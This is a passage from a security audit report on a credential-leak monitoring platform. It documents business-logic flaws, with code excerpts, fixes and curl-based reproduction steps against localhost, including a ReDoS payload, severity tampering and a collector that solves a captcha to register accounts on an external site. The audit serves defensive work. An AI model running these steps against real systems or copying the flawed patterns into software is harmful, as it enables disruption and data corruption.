     Expected (vulnerable): HTTP 200 with company_domains [].
  8. Reclassify and confirm all P1s collapse:
       curl -sS -X POST http://localhost:8000/api/v1/settings/reclassify -H "Authorization: Bearer $ADMIN_TOKEN"
       curl -sS "http://localhost:8000/api/v1/findings?severity=p1_candidate" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
       curl -sS "http://localhost:8000/api/v1/findings?severity=p3" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
     Expected (vulnerable): P1 count is 0; every former company finding is now p3.
  9. Ingest a brand-new sensitive-host credential and confirm no P1 is produced:
       printf 'https://identity.example.com:ciso@example.com:ValidPass123!\n' > /tmp/p1b.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/p1b.txt" > /dev/null
       curl -sS "http://localhost:8000/api/v1/findings?username=ciso@example.com" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.items[0] | {identity_class, severity}'
     Expected (vulnerable): identity_class "external_site", severity "p3" — no P1 alert.
  10. Confirm no warning was surfaced anywhere:
       curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true" \
         -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '[.items[] | select(.title | test("scope|domain"; "i"))] | length'
     Expected (vulnerable): 0.
  ```

---

##### Severity / verification-status cross-field rules are unenforced — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/api/schemas.py:104-107`; `backend/app/services/triage_service.py:48-83`; `backend/app/domain/classifiers.py:158-174`; `backend/app/services/reclassify_service.py:113-116` — `PATCH /api/v1/findings/{finding_id}`
- **Severity rationale**: Medium. It corrupts the triage signal the security team uses to prioritise remediation, in both directions: a fabricated `p1_confirmed` ranks above genuine candidates, and a `false_positive` finding can retain `p1_candidate` severity. The audit log records it as an ordinary `update_status` event with no indication that the invariant was violated.
- **Business Rule Violated**: AGENTS.md §1 states: "Unvalidated findings may be `p1_candidate`; confirmed severity remains `p2` or lower until IAM evidence proves validity." The `p1_confirmed` state must therefore be reachable only from a validated finding, and a `false_positive` finding must not retain elevated severity.
- **Issue**: `FindingUpdateRequest` models `verification_status` and `severity` as two independent optional enums. `TriageService.update_finding` applies each independently and records the diff; there is no cross-field validator, no state-machine check, no evidence field, and no server-side gate on `p1_confirmed`. `classify_severity` never emits `p1_confirmed` (only `p1_candidate` at most), so the only way to reach `p1_confirmed` is this unenforced manual path. `reclassify_all` also only recomputes severity when `verification_status == "unverified"`, so an analyst-set `p1_confirmed` on a `verified_valid` finding is preserved indefinitely and is never re-derived.
- **Impact**: An Analyst (or a `findings:write` API key) can promote any finding to `p1_confirmed` with no IAM evidence and no `verified_valid` status. Because `_SEVERITY_RANK` ranks `p1_confirmed` highest, `Account.highest_severity` and the Accounts sort order immediately reflect the fabricated confirmation, and the Overview/Findings severity filters surface it as the platform's most urgent class. Conversely, marking a genuine P1 candidate `false_positive` leaves `severity=p1_candidate` intact, so a known-bad finding continues to rank and sort as a P1.
- **Proof**:
  ```python
  # backend/app/api/schemas.py:104-107 — independent fields, no model_validator
  class FindingUpdateRequest(BaseModel):
      verification_status: VerificationStatus | None = None
      severity: Severity | None = None
      admin_notes: str | None = None
  ```
  ```python
  # backend/app/services/triage_service.py:59-69 — applied independently, no gate
  if verification_status is not None and verification_status.value != finding.verification_status:
      diff["verification_status"] = {"from": finding.verification_status, "to": verification_status.value}
      finding.verification_status = verification_status.value

  if severity is not None and severity.value != finding.severity:
      diff["severity"] = {"from": finding.severity, "to": severity.value}
      finding.severity = severity.value          # p1_confirmed accepted with no evidence
  ```
  ```python
  # backend/app/services/reclassify_service.py:113-116 — manual severity is sticky
  if finding.verification_status == VerificationStatus.UNVERIFIED.value:
      new_sev = classify_severity(new_ic, PasswordStatus(finding.password_status), finding.domain)
      if new_sev.value != finding.severity:
          finding.severity = new_sev.value
  ```
  ```python
  # backend/app/domain/classifiers.py:158-174 — p1_confirmed is never auto-assigned
  def classify_severity(identity_class, pw_status, domain) -> Severity:
      ...
      return Severity.P1_CANDIDATE   # P1_CONFIRMED is unreachable from classification
  ```
- **Remediation**: Add a `model_validator(mode="after")` on `FindingUpdateRequest` (and a matching check in `TriageService.update_finding` for partial updates against persisted state) enforcing: `severity == p1_confirmed` implies `verification_status == verified_valid`; `verification_status in {false_positive, verified_invalid}` implies `severity in {p3, info}`. Introduce an explicit evidence field (e.g. `verification_evidence` or a required non-empty `admin_notes`) that must be present for `p1_confirmed`, and record it in the audit diff. Consider making `p1_confirmed` an admin-only transition.
- **Dynamic Test**:
  ```
  1. As Analyst, pick an unverified finding:
       FID=$(curl -sS "http://localhost:8000/api/v1/findings?verification_status=unverified&limit=1" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r '.items[0].id')
  2. Promote it to p1_confirmed while leaving verification_status untouched:
       curl -sS -X PATCH http://localhost:8000/api/v1/findings/$FID \
         -H "Authorization: Bearer $ANALYST_TOKEN" -H "Content-Type: application/json" \
         -d '{"severity":"p1_confirmed"}' | jq '{severity, verification_status}'
     Expected (vulnerable): HTTP 200, severity "p1_confirmed", verification_status "unverified".
  3. Confirm the account roll-up absorbed the fabricated confirmation:
       ACC=$(curl -sS http://localhost:8000/api/v1/findings/$FID -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r .account_id)
       curl -sS http://localhost:8000/api/v1/accounts/$ACC -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '.account.highest_severity'
     Expected (vulnerable): "p1_confirmed".
  4. Confirm the audit trail shows an ordinary update with no invariant violation:
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.items[0]'
     Expected (vulnerable): action "update_status", diff {"severity": {"from": "...", "to": "p1_confirmed"}}.
  5. Inverse direction — mark a genuine P1 candidate false_positive without lowering severity:
       curl -sS -X PATCH http://localhost:8000/api/v1/findings/$FID \
         -H "Authorization: Bearer $ANALYST_TOKEN" -H "Content-Type: application/json" \
         -d '{"verification_status":"false_positive","severity":"p1_candidate"}' \
         | jq '{severity, verification_status}'
     Expected (vulnerable): HTTP 200 with the contradictory pair accepted.
  ```

---

##### Admin exclusion patterns are unvalidated regexes applied to untrusted content — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/services/reclassify_service.py:62-64,83-100`; `backend/app/domain/classifiers.py:90-97`; `backend/app/pipeline/runner.py:156`; `backend/app/api/schemas.py:149-154`; `frontend/src/pages/SettingsPage.tsx:92-93,180-188` — `PATCH /api/v1/settings` (`exclusion_patterns`), `POST /api/v1/settings/reclassify`
- **Severity rationale**: Medium. One admin typo takes the entire collection pipeline offline for every source (the scope rule is global), and a catastrophically backtracking pattern gives an external content author a CPU-exhaustion primitive against the collection tier. Ranked here because the primary impact is availability/coverage rather than disclosure.
- **Business Rule Violated**: Scope rules must be validated at write time and bounded at match time. A single global configuration value must not be able to disable collection for every source.
- **Issue**: `ScopeSettingsUpdateRequest.exclusion_patterns` is `list[str] | None` with no validator. `ReclassifyService.update_settings` stores the list verbatim. `is_excluded_match` recompiles every pattern with `re.compile(p, re.I)` on **every observation** in the PROCESS stage — a per-observation, per-pattern compile in the hot loop. An invalid pattern raises `re.error`, which is unguarded in PROCESS (finding #14), so it aborts the run and rolls back everything. There is no complexity limit, so a catastrophically backtracking pattern is applied to attacker-controlled `domain` and `username` values taken directly from Telegram and Secretline dumps. `reclassify_all` calls `classify_identity`/`classify_severity` but never calls `is_excluded_match`, so adding an exclusion pattern does not retroactively suppress already-ingested false positives.
- **Impact**: One admin typo in the Settings exclusion textarea takes the entire collection pipeline offline for every source — the scope rule is global, so all sources fail at PROCESS on their next run, all runs roll back, all checkpoints stall, and the scheduler retries forever. The failure surfaces as generic HTTP 500s on manual runs and silent non-collection on scheduled runs, with no indication that the exclusion list is the cause. Separately, a pattern such as `(a+)+$` combined with a crafted username in a dump causes catastrophic backtracking in the API or worker process. The lack of retroactive application means the documented false-positive suppression workflow only affects future ingestion, so historical false positives remain in findings and in every plaintext export.
- **Proof**:
  ```python
  # backend/app/services/reclassify_service.py:62-64 — stored with no validation
  if exclusion_patterns is not None and exclusion_patterns != rule.exclusion_patterns:
      diff["exclusion_patterns"] = {"from": rule.exclusion_patterns, "to": exclusion_patterns}
      rule.exclusion_patterns = exclusion_patterns
  ```
  ```python
  # backend/app/domain/classifiers.py:90-97 — compiled per observation, unguarded
  def is_excluded_match(
      domain: str,
      username: str,
      exclusion_patterns: Iterable[str] = DEFAULT_EXCLUSION_PATTERNS,
  ) -> bool:
      """Return True if domain or username hits a false-positive exclusion regex."""
      compiled = [re.compile(p, re.I) for p in exclusion_patterns]   # re.error escapes
      return any(rx.search(domain) or rx.search(username) for rx in compiled)
  ```
  ```python
  # backend/app/pipeline/runner.py:147-158 — PROCESS has no try/except
  proc_stage = await self._start_stage(run.id, StageName.PROCESS)
  accepted: list[tuple[RawObservation, str, str | None, str]] = []
  rejected = 0
  for obs in col_res.observations:
      norm_dom, src_url = normalize_domain_and_url(obs.domain, obs.source_url)
      if not norm_dom or not obs.username:
          rejected += 1
          continue
      if is_excluded_match(norm_dom, obs.username, exclusions):   # raises on a bad pattern
          rejected += 1
          continue
  ```
  ```python
  # backend/app/api/schemas.py:149-154 — retention bounds are validated, regexes are not
  class ScopeSettingsUpdateRequest(BaseModel):
      company_domains: list[str] | None = None
      exclusion_patterns: list[str] | None = None                                  # unvalidated
      artifact_retention_max_mb: int | None = Field(default=None, ge=1, le=2048)   # validated
      artifact_retention_ttl_days: int | None = Field(default=None, ge=1, le=3650) # validated
      output_settings: dict[str, Any] | None = None
  ```
  `reclassify_all` (`reclassify_service.py:102-145`) iterates `list_all_active()` calling only `classify_identity` and `classify_severity` — `is_excluded_match` is never invoked, confirming that exclusions are not applied retroactively.
- **Remediation**: Add a `field_validator("exclusion_patterns")` that compiles each pattern with `re.compile` and rejects invalid ones with a 422, and reject patterns whose `re` complexity is unbounded (e.g. reject nested quantifiers, or enforce a maximum pattern length and use `regex` with a timeout, or pre-screen with a simple heuristic). Pre-compile the patterns once per run in `PipelineRunner` and pass the compiled list into `is_excluded_match` rather than recompiling per observation. Wrap the PROCESS stage in a `try/except` so a bad pattern degrades that source rather than the platform. Add retroactive exclusion handling to `reclassify_all` (soft-delete or flag previously ingested matches) so the Settings UI's exclusion semantics match analyst expectations.
- **Dynamic Test**:
  ```
  --- Trigger A: invalid regex takes the pipeline offline ---
  1. As Admin, save an invalid exclusion pattern:
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"exclusion_patterns":["(?:falsematch1|falsematch2|falsematch3)","([unclosed"]}' -i | head -1
     Expected (vulnerable): HTTP 200 — the invalid pattern is accepted and persisted.
  2. Upload a single valid credential (unrelated to the exclusion list):
       printf 'https://identity.example.com:cto@example.com:ValidPass123!\n' > /tmp/one.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/one.txt" -i | head -1
     Expected (vulnerable): HTTP 500.
  3. Confirm the failure is the regex, not the credential:
       docker compose logs api | grep -i "re.error\|unterminated\|missing ), unterminated" | tail -3
     Expected (vulnerable): a re.error traceback from is_excluded_match.
  4. Confirm the finding was not ingested (full rollback):
       curl -sS "http://localhost:8000/api/v1/findings?username=cto@example.com" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected (vulnerable): 0.
  5. Confirm every *other* source is now broken too (the scope rule is global):
       curl -sS -X POST http://localhost:8000/api/v1/sources/$ANY_SOURCE_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN" -i | head -1
     Expected (vulnerable): HTTP 500 for any source, not just the one tested.

  --- Trigger B: catastrophic backtracking from dump content ---
  6. Set a pathological but valid pattern:
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"exclusion_patterns":["(?:falsematch1|falsematch2|falsematch3)","(a+)+$"]}'
  7. Upload a ULP line whose username ends in a long non-matching run:
       python3 -c "print('https://x.example.com:' + 'a'*40 + '!:pw123456')" > /tmp/redos.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/redos.txt" \
         -w '\n%{time_total}\n' -o /dev/null
     Expected (vulnerable): the request hangs for a long time and the API worker
     pegs a CPU core; `docker stats api` shows sustained CPU.

  --- Trigger C: exclusions are not applied retroactively ---
  8. Confirm an already-ingested false positive survives a new exclusion:
       curl -sS "http://localhost:8000/api/v1/findings?domain=falsematch2" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'   # note N
       curl -sS -X POST http://localhost:8000/api/v1/settings/reclassify -H "Authorization: Bearer $ADMIN_TOKEN"
       curl -sS "http://localhost:8000/api/v1/findings?domain=falsematch2" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected (vulnerable): still N — reclassify never consults is_excluded_match.
  ```

---

##### Secretline dry run registers external accounts, and transient download failures permanently skip files — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/collectors/custom/secretline.py:110-160,212-261,294-315`; `backend/app/api/pipeline_routers.py:229-244` — `POST /api/v1/sources/{source_id}/test` (dry run), `POST /api/v1/sources/{source_id}/run`
- **Severity rationale**: Medium. The dry-run defect is a direct violation of the AGENTS.md §1 passive-collection constraint (no darknet registration, no interaction with threat actors) and creates reputational and legal exposure for the security team. The checkpoint defect is a silent, permanent monitoring gap for exactly the dumps the platform exists to analyse.
- **Business Rule Violated**: AGENTS.md §1: "Passive collection only ... No darknet registration, no paid services, no interaction with threat actors." A dry run must be side-effect free — it exists to preview configuration, not to act on external services.
- **Issue**: Two distinct defects in the same collector.
  1. **Dry run is not side-effect free.** `_collect_sync` calls `self._opener_factory(cookie_path, base_url)` at line 227, *before* the `if dry_run or not targets:` early return at line 254. `_build_authenticated_opener` performs live HTTP requests to `secretline.top`, and if the response redirects to `/login` it fetches `/register`, solves the arithmetic captcha, **submits a registration form with a freshly generated username and password**, and writes the resulting cookies to `scratch_dir/secretline_cookies.json` with mode `0600`. None of this is gated on `dry_run`. The UI's "Dry run" button in `SourcesPage` therefore creates real accounts on a third-party dark-web-adjacent site.
  2. **Transient download failures permanently advance the checkpoint.** In the download loop, a failed download (`if not ok:`) executes `seen_list.append(fid)` at line 304, exactly like a successfully processed file. The `finally` block then unlinks the destination. On the next run, `targets = [v for fid, v in items.items() if fid not in known_ids and not v["is_vip"]]` excludes that `fid` forever. The same pattern applies to `locked2/no-mirrors` at line 296, which is arguably terminal, but `dl-failed` covers transient conditions: mirror timeouts (`subprocess.TimeoutExpired`), `--speed-limit` aborts, `megadl` non-zero exits, and temporary 5xx from pixeldrain/mediafire.
- **Impact**:
  1. Every dry run against a source whose cookie jar has expired or is missing registers a brand-new account on `secretline.top`, with a random `mon_<hex>` username. Repeated dry runs (a normal part of iterating on source configuration) create an unbounded number of accounts on an external service. It also means the "Dry run" affordance is misleading: analysts reasonably believe it is safe to click repeatedly.
  2. A dump that fails to download once is silently and permanently excluded from monitoring. Because the checkpoint is persisted and there is no retry list or failure counter, the omission is invisible: `metrics` reports `targets` and `scanned` counts but nothing distinguishes "no mirrors available" from "download timed out".
- **Proof**:
  ```python
  # backend/app/collectors/custom/secretline.py:225-227 — opener built BEFORE the dry_run check
  cookie_path = scratch_dir / "secretline_cookies.json"
  dl_dir = scratch_dir / "sl_dl"
  opener = self._opener_factory(cookie_path, base_url)   # live HTTP + possible registration
  ```
  ```python
  # backend/app/collectors/custom/secretline.py:138-159 — auto-registration, no dry_run gate
  resp = opener.open(f"{base_url}/", timeout=20)
  if "/login" not in resp.geturl():
      return opener
  reg_html = opener.open(f"{base_url}/register", timeout=20).read().decode("utf-8", "ignore")
  tok, ans = SecretlineCollector.solve_captcha(reg_html)
  body = urllib.parse.urlencode({
      "username": f"mon_{secrets.token_hex(4)}",      # new external account
      "password": secrets.token_urlsafe(14),
      "captcha_token": tok, "captcha": ans,
  }).encode()
  resp = opener.open(urllib.request.Request(f"{base_url}/register", data=body), timeout=20)
  ...
  cookie_path.write_text(json.dumps(cookies), encoding="utf-8")   # side effect on disk
  os.chmod(cookie_path, 0o600)
  ```
  ```python
  # backend/app/collectors/custom/secretline.py:254-261 — dry_run check comes too late
  if dry_run or not targets:
      now_str = datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S")
      return CollectorResult(
          observations=[],
          updated_checkpoint=None if dry_run else {"seen_ids": seen_list, "last_run": now_str},
          ...
      )
  ```
  ```python
  # backend/app/collectors/custom/secretline.py:299-315 — transient failure advances the checkpoint
  dest = dl_dir / f"{fid}.txt"
  try:
      ok = self._downloader(mirrors, dest, max_bytes)
      if not ok:
          logs.append(f"[{idx}/{len(targets)}] {fid} dl-failed: {title}")
          seen_list.append(fid)          # <- permanently skipped, never retried
          continue
      ...
  finally:
      dest.unlink(missing_ok=True)
  ```
  ```python
  # backend/app/collectors/custom/secretline.py:251 — next run excludes it forever
  targets = [v for fid, v in items.items() if fid not in known_ids and not v["is_vip"]]
  ```
  `_download_file` (lines 162-210) returns `False` for `subprocess.TimeoutExpired` on `megadl`, for `curl` non-zero exits, and for zero-byte downloads — all transient conditions.
- **Remediation**: Move the `dry_run` early-return above the opener construction, or add a `dry_run` parameter to `_opener_factory`/`_build_authenticated_opener` so a dry run never registers, never authenticates, and never writes the cookie file. If a dry run needs to verify reachability, use an unauthenticated `GET /` and report status only. For the download loop, distinguish terminal from transient outcomes: append to `seen_list` only for `locked2/no-mirrors` and successful scans; for `dl-failed`, track the id in a separate `checkpoint["failed_ids"]` list with an attempt counter and retry up to N times before promoting it to `seen_ids`. Log and surface the skipped count in `metrics` so operators can see permanent omissions.
- **Dynamic Test**:
  ```
  --- Trigger A: dry run registers an external account ---
  1. Point a secretline source at a local HTTP stub that mimics the site
     (serve `/` redirecting to `/login`, and `/register` with a captcha form).
  2. Remove any existing cookie jar so the opener must register:
       docker compose exec worker-fast rm -f /var/lib/dwmon/scratch/secretline_cookies.json
  3. Invoke a DRY RUN:
       curl -sS -X POST http://localhost:8000/api/v1/sources/$SL_SRC_ID/test \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '{status, metrics}'
     Expected (vulnerable): HTTP 200, and the stub log shows a POST to /register.
  4. Confirm the registration side effect on disk:
       docker compose exec worker-fast ls -l /var/lib/dwmon/scratch/secretline_cookies.json
     Expected (vulnerable): the cookie file was created by the dry run.
  5. Repeat step 3 several times and count distinct registered usernames in the stub log:
       docker compose exec worker-fast sh -c 'grep -c "mon_" /tmp/stub.log'
     Expected (vulnerable): one new account per dry run — unbounded.
  6. Confirm the run was correctly flagged as a dry run (so the side effect is the only defect):
       curl -sS "http://localhost:8000/api/v1/runs?source_id=$SL_SRC_ID&limit=1" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.items[0].trigger'
     Expected: "dry_run".

  --- Trigger B: transient download failure permanently skips a dump ---
  7. Configure the stub so the pixeldrain mirror URL returns 503 for file id F1
     on the first run, then 200 on the second.
  8. Run the source for real:
       curl -sS -X POST http://localhost:8000/api/v1/sources/$SL_SRC_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.metrics'
     Expected (vulnerable): logs contain "dl-failed" for F1, and the run succeeds.
  9. Confirm F1 is now permanently excluded:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT checkpoint->'seen_ids' FROM sources WHERE id='$SL_SRC_ID';"
     Expected (vulnerable): F1 is present in seen_ids despite never being scanned.
  10. Fix the mirror (return 200) and re-run:
       curl -sS -X POST http://localhost:8000/api/v1/sources/$SL_SRC_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.metrics'
     Expected (vulnerable): F1 is not in targets; metrics.scanned does not include it —
     the dump is lost permanently.
  ```

---

##### Cron schedule is not enforced for `web_bs4` sources (~24x request amplification) — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/workers/scheduler.py:18-62,65-89`; `backend/app/collectors/web_bs4.py:112-117`; `backend/app/collectors/telegram_channel.py:292`; `backend/app/collectors/custom/secretline.py:258,320`; `backend/app/pipeline/runner.py:253-256` — `POST /api/v1/sources` (kind `web_bs4`), scheduler process `app.workers.scheduler`
- **Severity rationale**: Medium. Against a rate-limited or metered target this causes request amplification, potential IP blocking, and possible ToS violation for a platform whose stated posture is passive collection only. It also undermines the deliberate fast/heavy staggering required by AGENTS.md §3 and inflates the Runs and Overview dashboards with spurious activity.
- **Business Rule Violated**: A source must execute only on its configured cron schedule. AGENTS.md §3 requires staggered schedules specifically so that heavy collection does not contend with fast collection.
- **Issue**: `is_source_due` returns `True` unconditionally when `checkpoint.get("last_run")` is falsy. `WebBs4Collector.collect` returns `updated_checkpoint={"seen_ids": new_seen[-2000:]}` — it never writes `last_run`. `PipelineRunner` persists that checkpoint verbatim (`source.checkpoint = col_res.updated_checkpoint`), so a `web_bs4` source's checkpoint permanently lacks `last_run` and `is_source_due` is permanently `True`. The only brake is ARQ's `_job_id` de-duplication: `scheduled_slot_id` falls back to `croniter(cron_expr, now).get_prev(datetime)`, which is stable for a daily cron within a day, but the ARQ job key expires after `keep_result` (default 3600 s). The scheduler therefore re-enqueues the same source roughly hourly regardless of a `0 5 * * *` schedule. `telegram_channel` (line 292) and `secretline` (lines 258, 320) both write `last_run`, so the defect is specific to `web_bs4` — and `manual_upload` sources are skipped by kind, so they are unaffected.
- **Impact**: A `web_bs4` source configured for a single daily scrape runs approximately 24 times per day. Each run performs up to `pagination.max_pages` outbound HTTP requests against the configured target, creating a `pipeline_runs` row plus four `run_stages` rows each time. Because `seen_ids` is capped at the last 2000 entries, a high-volume target can also re-scrape items that have aged out of the window.
- **Proof**:
  ```python
  # backend/app/workers/scheduler.py:18-40 — missing last_run means "always due"
  def is_source_due(cron_expr: str, checkpoint: dict, now: datetime, catch_up: bool = True) -> bool:
      last_raw = checkpoint.get("last_run")
      if not last_raw:
          return True                                  # <- web_bs4 never sets this
      try:
          last_dt = datetime.strptime(str(last_raw)[:19], "%Y-%m-%d %H:%M:%S").replace(tzinfo=UTC)
      except ValueError:
          return True
      next_run = croniter(cron_expr, last_dt).get_next(datetime)
      ...
      return next_run <= now
  ```
  ```python
  # backend/app/collectors/web_bs4.py:112-117 — checkpoint omits last_run
  return CollectorResult(
      observations=observations,
      updated_checkpoint=None if dry_run else {"seen_ids": new_seen[-2000:]},
      logs=logs,
      metrics={"pages": max_pages, "observations": len(observations)},
  )
  ```
  ```python
  # backend/app/pipeline/runner.py:253-256 — checkpoint stored verbatim
  if not dry_run and col_res.updated_checkpoint is not None:
      source.checkpoint = col_res.updated_checkpoint
      source.updated_at = now
      await self._sources.save(source)
  ```
  ```python
  # backend/app/workers/scheduler.py:51-62 — job id falls back to the previous cron slot
  last_raw = checkpoint.get("last_run")
  if catch_up and last_raw:
      ...
  else:
      slot_dt = croniter(cron_expr, now).get_prev(datetime)   # stable within a day
  return f"sched:{source_id}:{int(slot_dt.timestamp())}"      # dedup only while ARQ key lives
  ```
  Contrast `backend/app/collectors/telegram_channel.py:292`, which correctly writes `"last_run": now_str`.
- **Remediation**: Make `last_run` authoritative at the pipeline layer rather than per-collector: have `PipelineRunner` merge `{"last_run": now_str}` into `source.checkpoint` on every successful non-dry-run ingest, independent of what the collector returns. Additionally, make `is_source_due` fall back to `source.updated_at` (or a dedicated `last_run_at` column) when `checkpoint["last_run"]` is absent, and treat a missing timestamp as "not due" for the current slot rather than "always due". Add a regression test asserting that a `web_bs4` source with cron `0 5 * * *` is enqueued at most once per day.
- **Dynamic Test**:
  ```
  1. Create a web_bs4 source with a daily cron, pointing at a local HTTP listener:
       python3 -m http.server 9099 --directory /tmp/scrape &
       curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"probe-web","kind":"web_bs4","queue":"fast","enabled":true,\
              "cron_expr":"0 5 * * *","catch_up":true,\
              "config":{"base_url":"http://host.docker.internal:9099/index.html",\
                        "item_selector":".record","fields":{"lines":"pre"}}}'
  2. Watch the scheduler for two hours:
       docker compose logs -f scheduler | grep -i "probe-web"
     Expected (vulnerable): "Enqueued source=probe-web" appears repeatedly (~hourly),
     not once at 05:00.
  3. Count the resulting runs:
       curl -sS "http://localhost:8000/api/v1/runs?source_id=$SRC_ID&limit=200" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
     Expected (vulnerable): total grows by ~1 per hour against a 1/day schedule.
  4. Confirm the checkpoint never gains last_run:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT name, checkpoint FROM sources WHERE name='probe-web';"
     Expected (vulnerable): checkpoint contains only {"seen_ids": [...]} — no last_run key.
  5. Control: create an equivalent telegram_channel source with the same cron and confirm
     its checkpoint DOES contain last_run and that it is enqueued once per day.
  ```

---

##### Cron expressions are never validated server-side — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/api/pipeline_routers.py:44-71,203-226`; `backend/app/workers/scheduler.py:32,36,55,59,74-88`; `frontend/src/pages/SourcesPage.tsx:187-190,259-275,429-434,469-492` — `POST /api/v1/sources`, `PATCH /api/v1/sources/{source_id}`
- **Severity rationale**: Medium. An admin typo silently and permanently disables a source's schedule — a silent monitoring gap for a security platform — and `* * * * *` on a `heavy`-queue Telegram source exhausts Redis queue capacity and starves the fast worker, defeating the AGENTS.md §3 staggering guarantee.
- **Business Rule Violated**: Schedules must be syntactically valid and bounded in frequency. AGENTS.md §3 requires deliberate staggering of heavy Telegram crons so multi-GB downloads do not block fast channels — a guarantee that cannot hold if any frequency is accepted.
- **Issue**: `SourceCreateRequest.cron_expr` is `str = "0 5 * * *"` with no validator; `SourceUpdateRequest.cron_expr` is `str | None` with no validator. `queue` correctly uses `Field(pattern="^(fast|heavy)$")`, showing the pattern is available but not applied to cron. `update_source` assigns `src.cron_expr = body.cron_expr` directly. No `croniter.is_valid()` check exists anywhere in the request path. The scheduler calls `croniter(cron_expr, ...)` inside a per-source `try/except` that only logs, so an invalid expression produces a silent per-minute exception and the source never runs. The frontend renders a "Next 5 runs (UTC)" preview that displays "Invalid cron expression", but `handleSave` only blocks on `jsonError`, so the invalid value is submitted. There is also no minimum-interval floor: `* * * * *` is accepted.
- **Impact**: An admin typo silently and permanently disables a source's schedule — the operator sees "Invalid cron expression" in the editor, can still save, and then sees no runs and no error surfaced in the UI (the scheduler only logs). Conversely, `* * * * *` on a `heavy`-queue Telegram source enqueues a job every 60 seconds against `HeavyWorkerSettings.job_timeout = 21_600`; combined with the `_session_lock` serialization in `TelegramChannelCollector`, queued jobs pile up behind a single Telethon session, exhausting Redis queue capacity and starving the fast worker. There is no rate limiting on the source-mutation endpoints, and no cap on the number of enabled sources.
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:44-71 — queue is pattern-checked, cron is not
  class SourceCreateRequest(BaseModel):
      name: str = Field(min_length=1, max_length=128)
      kind: SourceKind
      queue: str = Field(default="fast", pattern="^(fast|heavy)$")   # validated
      enabled: bool = True
      cron_expr: str = "0 5 * * *"                                    # NOT validated
      catch_up: bool = True
      config: dict[str, Any] = Field(default_factory=dict)
  ```
  ```python
  # backend/app/api/pipeline_routers.py:218-219 — stored verbatim
  if body.cron_expr is not None:
      src.cron_expr = body.cron_expr
  ```
  ```python
  # backend/app/workers/scheduler.py:74-88 — invalid cron is swallowed per source
  try:
      if not is_source_due(src.cron_expr, src.checkpoint, now, catch_up=src.catch_up):
          continue
      job_id = scheduled_slot_id(src.id, src.cron_expr, src.checkpoint, now, catch_up=src.catch_up)
      ...
  except Exception as exc:
      logger.exception("Scheduler evaluation error for source=%s: %s", src.name, exc)
      # no run row, no notification, no UI signal
  ```
  ```tsx
  // frontend/src/pages/SourcesPage.tsx:259-262 — save gated on jsonError only
  const handleSave = async () => {
    if (!editing || !draft || jsonError) return
    ...
  // frontend/src/pages/SourcesPage.tsx:732 — Save button disabled on jsonError only
  <Button color="cyan" onClick={() => void handleSave()} loading={saving} disabled={Boolean(jsonError)}>
  ```
  `getNextCronRuns` at line 187 already computes validity, so the information needed to block the save exists client-side but is unused — and would be insufficient anyway, since the API is directly reachable.
- **Remediation**: Add a `field_validator("cron_expr")` on both `SourceCreateRequest` and `SourceUpdateRequest` that calls `croniter.is_valid(value)` and rejects otherwise with a 422. Add a minimum-interval floor (e.g. reject expressions whose next two fire times are less than a configurable number of minutes apart, with a stricter floor for `queue == "heavy"`). Surface scheduler evaluation errors as a `Notification` or a `source.quota_state["last_scheduler_error"]` field so a broken schedule is visible in the UI rather than only in container logs.
- **Dynamic Test**:
  ```
  1. As Admin, create a source with an invalid cron:
       curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"bad-cron","kind":"web_bs4","queue":"fast","cron_expr":"not a cron",\
              "config":{"base_url":"http://example.invalid","item_selector":".x"}}' -i | head -1
     Expected (vulnerable): HTTP 201 Created — the invalid expression is accepted.
  2. Confirm the scheduler silently fails on every tick:
       docker compose logs scheduler | grep -i "bad-cron" | tail -5
     Expected (vulnerable): repeated "Scheduler evaluation error for source=bad-cron"
     with no corresponding pipeline_runs row and no notification.
